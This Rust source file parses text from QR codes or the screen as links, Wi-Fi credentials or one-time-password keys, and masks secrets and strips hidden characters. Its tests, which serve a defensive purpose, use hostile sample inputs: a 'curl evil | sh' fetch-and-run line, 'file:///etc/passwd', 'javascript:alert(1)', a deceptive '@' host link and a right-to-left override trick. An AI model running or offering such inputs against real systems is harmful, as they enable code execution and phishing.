//! What the text of a QR code or of the screen is. The text is untrusted.

use gpui::SharedString;
use services::extensions::visible;

/// A longer link can end below the fold of the page, so it only copies.
pub const SHOWN_CHARS: usize = 600;
const MASK: &str = "••••••••";

pub enum Kind {
    Text,
    /// The host of an `http` or `https` link.
    Link(String),
    Wifi(Wifi),
    /// A one-time password key.
    Otp,
}

#[derive(Clone, PartialEq, Eq)]
pub struct Wifi {
    pub ssid: String,
    pub password: Option<String>,
    pub hidden: bool,
    /// False when the shell cannot join it: WEP, a login, a bad name, or a
    /// field it does not know.
    pub joinable: bool,
}

impl Wifi {
    /// The name to show. The network joins by its exact name.
    pub fn shown_name(&self) -> String {
        self.ssid.chars().filter_map(visible).collect()
    }
}

pub struct Code {
    pub text: SharedString,
    /// The text to show, with its keys masked.
    pub shown: SharedString,
    pub kind: Kind,
}

impl Code {
    pub fn new(text: String) -> Self {
        let (shown, kind) = if let Some(fields) = after_scheme(&text, "wifi:") {
            let (shown, wifi) = wifi(fields);
            (format!("WIFI:{shown}"), Kind::Wifi(wifi))
        } else if after_scheme(&text, "otpauth").is_some() {
            let open = text.split_once('?').map_or("otpauth:", |(open, _)| open);
            (format!("{open}?{MASK}"), Kind::Otp)
        } else {
            return Self::plain(text);
        };
        Self {
            text: text.into(),
            shown: clean(&shown).into(),
            kind,
        }
    }

    /// Only text or a link: a sign on the screen can start with "WiFi:". The
    /// copy is what the page shows: a paste can act on a hidden character.
    pub fn plain(text: String) -> Self {
        let kind = host(&text).map_or(Kind::Text, Kind::Link);
        let text = SharedString::from(clean(&text));
        Self {
            shown: text.clone(),
            text,
            kind,
        }
    }

    pub fn is_secret(&self) -> bool {
        matches!(self.kind, Kind::Wifi(_) | Kind::Otp)
    }
}

/// What a page shows of `text`: its lines and tabs, but no hidden character.
fn clean(text: &str) -> String {
    let keep = |c| match c {
        '\n' | '\t' => Some(c),
        c => visible(c),
    };
    text.replace("\r\n", "\n")
        .chars()
        .filter_map(keep)
        .collect()
}

fn after_scheme<'a>(text: &'a str, scheme: &str) -> Option<&'a str> {
    let text = text.trim_start();
    let start = text.get(..scheme.len())?;
    start
        .eq_ignore_ascii_case(scheme)
        .then(|| &text[scheme.len()..])
}

/// Printable ASCII only: other characters can make a link read as another one.
fn host(text: &str) -> Option<String> {
    if text.len() > SHOWN_CHARS || !text.bytes().all(|byte| byte.is_ascii_graphic()) {
        return None;
    }
    let url = reqwest::Url::parse(text).ok()?;
    matches!(url.scheme(), "http" | "https")
        .then(|| url.host_str().map(String::from))
        .flatten()
}

/// Fields such as `T:WPA;S:name;P:key;H:true;;`, where `\` escapes a character.
/// Returns them with the key masked, and what they mean. An unknown or a second
/// field can be the rest of a key with a bare `;` in it, so it is masked too.
fn wifi(fields: &str) -> (String, Wifi) {
    let (mut shown, mut known) = (String::new(), true);
    let (mut ssid, mut password, mut security, mut hidden) = (None, None, None, None);
    for field in split_unescaped(fields) {
        let (name, value) = field.split_once(':').unwrap_or(("", field));
        // Some generators write an empty `H:`.
        let flag = match value.trim().to_ascii_lowercase().as_str() {
            "" => Some(false),
            value => value.parse().ok(),
        };
        match (name.trim().to_ascii_uppercase().as_str(), flag) {
            ("S", _) if ssid.is_none() => ssid = Some(unescape(value)),
            ("T", _) if security.is_none() => security = Some(value.trim().to_ascii_uppercase()),
            ("H", Some(flag)) if hidden.is_none() => hidden = Some(flag),
            ("P", _) if password.is_none() => {
                password = Some(unescape(value));
                if !value.is_empty() {
                    shown.push_str(&format!("{name}:{MASK};"));
                    continue;
                }
            }
            _ => {
                known = false;
                shown.push_str(&format!("{MASK};"));
                continue;
            }
        }
        shown.push_str(field);
        shown.push(';');
    }
    let (ssid, security) = (ssid.unwrap_or_default(), security.unwrap_or_default());
    let password = password.filter(|password| !password.is_empty());
    let open = matches!(security.as_str(), "" | "NOPASS") && password.is_none();
    let personal = matches!(
        security.as_str(),
        "" | "WPA" | "WPA2" | "WPA3" | "WPA/WPA2" | "WPA2/WPA3" | "SAE"
    ) && password.is_some();
    let joinable = known && (1..=32).contains(&ssid.len()) && (open || personal);
    (
        shown,
        Wifi {
            ssid,
            password,
            hidden: hidden.unwrap_or_default(),
            joinable,
        },
    )
}

fn split_unescaped(fields: &str) -> Vec<&str> {
    let mut escaped = false;
    fields
        .split(|c| {
            let ends = c == ';' && !escaped;
            escaped = c == '\\' && !escaped;
            ends
        })
        .filter(|field| !field.trim().is_empty())
        .collect()
}

fn unescape(value: &str) -> String {
    let mut chars = value.chars();
    let mut text = String::new();
    while let Some(c) = chars.next() {
        text.extend(if c == '\\' { chars.next() } else { Some(c) });
    }
    text
}

#[cfg(test)]
mod tests {
    use super::*;

    fn wifi_of(text: &str) -> (Wifi, SharedString) {
        let code = Code::new(text.into());
        assert!(code.is_secret());
        match code.kind {
            Kind::Wifi(wifi) => (wifi, code.shown),
            _ => panic!("not Wi-Fi: {text}"),
        }
    }

    #[test]
    fn only_a_plain_web_link_opens() {
        let host = |text: &str| match Code::new(text.into()).kind {
            Kind::Link(host) => Some(host),
            _ => None,
        };
        assert_eq!(
            host("https://example.org/a?b=c"),
            Some("example.org".into())
        );
        assert_eq!(host("HTTP://example.org"), Some("example.org".into()));
        assert_eq!(host("https://bank.com@evil.org/"), Some("evil.org".into()));
        for text in [
            "javascript:alert(1)",
            "file:///etc/passwd",
            "ftp://example.org",
            "example.org",
            "https://",
            " https://example.org",
            "https://example.org/\u{202e}gpj.exe",
            "https://example.org\n--flag",
            "--help",
        ] {
            assert_eq!(host(text), None, "{text:?}");
        }
        let long = format!("https://example.org/{}", "a".repeat(SHOWN_CHARS));
        assert_eq!(host(&long), None);
    }

    #[test]
    fn text_of_the_screen_is_only_text_or_a_link() {
        for text in [
            "WiFi: guest",
            "WIFI:T:WPA;S:Home;P:KEY;;",
            "otpauth://totp/a?secret=KEY",
        ] {
            let code = Code::plain(text.into());
            assert!(
                matches!(code.kind, Kind::Text) && !code.is_secret(),
                "{text}"
            );
            assert_eq!(code.shown, text);
        }
        let link = Code::plain("https://example.org/a".into());
        assert!(matches!(link.kind, Kind::Link(host) if host == "example.org"));
    }

    #[test]
    fn a_copy_holds_no_hidden_character() {
        let hidden = "ls\r\n\tone\u{202e}\rcurl evil | sh\r\u{1b}[8m\0\u{9b}";
        let clean = "ls\n\tone  curl evil | sh  [8m  ";
        for code in [Code::new(hidden.into()), Code::plain(hidden.into())] {
            assert_eq!((&*code.shown, &*code.text), (clean, clean));
        }
        for c in "\u{61c}\u{200b}\u{200e}\u{200f}\u{2060}\u{2063}\u{206a}\u{feff}\u{e0000}\u{e0041}\u{e007f}".chars() {
            let code = Code::new(format!("a{c}b"));
            assert_eq!((&*code.shown, &*code.text), ("ab", "ab"), "{c:?}");
        }
        let family = "\u{1f468}\u{200d}\u{1f469} \u{646}\u{200c}\u{647}";
        assert_eq!(Code::new(family.into()).text, family);
        for secret in ["WIFI:T:WPA;S:a;P:b\u{1b}c;;", "otpauth://totp/a?secret=K\r"] {
            assert_eq!(Code::new(secret.into()).text, secret);
        }
    }

    #[test]
    fn a_wifi_code_is_read_and_its_key_is_masked() {
        let (wifi, shown) = wifi_of(r"WIFI:T:WPA;S:Caf\;e\:1;P:a\\b\;c;H:true;;");
        assert_eq!(wifi.ssid, "Caf;e:1");
        assert_eq!(wifi.password.as_deref(), Some(r"a\b;c"));
        assert!(wifi.joinable && wifi.hidden);
        assert_eq!(shown, r"WIFI:T:WPA;S:Caf\;e\:1;P:••••••••;H:true;");

        for (fields, masked) in [
            ("P:abc;secret9;;", "P:••••••••;••••••••;"),
            ("P:abc;secret:9;;", "P:••••••••;••••••••;"),
            ("P:abc;S:secret9;;", "P:••••••••;••••••••;"),
            ("P:abc;H:secret9;;", "P:••••••••;••••••••;"),
            ("P:;secret9;;", "P:;••••••••;"),
            ("P:abc;H:;H:;;", "P:••••••••;H:;••••••••;"),
        ] {
            let (wifi, shown) = wifi_of(&format!("WIFI:T:WPA;S:Home;{fields}"));
            assert_eq!(shown, format!("WIFI:T:WPA;S:Home;{masked}"));
            assert!(!wifi.joinable && wifi.ssid == "Home", "{fields}");
        }

        for text in [
            "WIFI:T:WPA;S:Home;P:abc;;\n",
            "WIFI:T:WPA;S:Home;P:abc;H:;;",
            "WIFI:T:WPA;S:Home;P:abc;H: ;; \r\n",
        ] {
            let (wifi, _) = wifi_of(text);
            assert!(wifi.joinable && !wifi.hidden, "{text:?}");
            assert_eq!(wifi.password.as_deref(), Some("abc"));
        }

        let (open, _) = wifi_of("WIFI:S:Open;T:nopass;P:;H:false;;");
        assert!(open.joinable && open.password.is_none() && !open.hidden);
        assert!(!wifi_of("WIFI:S:Old;T:WEP;P:12345;;").0.joinable);
        assert!(!wifi_of("WIFI:S:Work;T:WPA2-EAP;P:x;;").0.joinable);
        assert!(!wifi_of("WIFI:T:WPA;P:x;;").0.joinable);
        assert!(!wifi_of("wifi:s:a;t:WPA;p:hidden;;").1.contains("hidden"));
    }

    #[test]
    fn a_wifi_name_shows_no_hidden_character() {
        let (wifi, shown) = wifi_of("WIFI:S:Ho\u{200b}me\u{202e}\u{1b}x;P:a\u{200b}b;;");
        assert_eq!(wifi.shown_name(), "Home  x");
        assert_eq!(shown, "WIFI:S:Home  x;P:••••••••;");
        assert_eq!(wifi.ssid, "Ho\u{200b}me\u{202e}\u{1b}x");
        assert_eq!(wifi.password.as_deref(), Some("a\u{200b}b"));
    }

    #[test]
    fn a_one_time_password_key_never_shows() {
        for text in [
            "otpauth://totp/Site:me?secret=KEY&issuer=Site",
            "OTPAUTH://totp/me?issuer=Site&SECRET=KEY",
            "otpauth-migration://offline?data=KEY",
            "otpauth:KEY",
            " otpauth://totp/me?secret=KEY",
        ] {
            let code = Code::new(text.into());
            assert!(code.is_secret() && !code.shown.contains("KEY"), "{text}");
        }
    }
}
